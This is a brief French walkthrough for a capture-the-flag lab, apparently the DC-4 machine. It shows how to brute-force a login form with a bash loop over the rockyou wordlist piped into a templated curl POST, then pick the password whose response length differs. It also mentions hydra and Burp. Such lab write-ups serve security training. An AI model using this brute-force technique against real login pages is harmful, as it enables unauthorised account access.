````
for PASSWORD in $(cat /usr/share/wordlists/rockyou.txt); do echo $PASSWORD; done
````
Ce script va lister les mots de passe de la liste Rockyou.
````
curl -s -X XXMETHOD -F "XXPARAM1=admin" -F "XXPARAM2=megapassword"  http://dc-4/XXURL | wc;
````
On enlève -v pour ne plus afficher les entêtes, et on ajoute -s pour que la redirection vers le pipe soit silencieuse. Enfin on compte le nombre de caractères de la réponse.
Ajoute le curl à la suite du echo $PASSWORD; curlxxx |wc; done.
Identifie le mot de passe qui génère une réponse différente des autres...
Le flag est ce mot de passe.

Bien sur, on peut utiliser hydra ou burp, mais c'est si simple à la main, pourquoi faire compliqué ?
On peut aussi le faire avec quelques lignes de python.
Le jour ou il faut customiser un peu, on est prêt :)
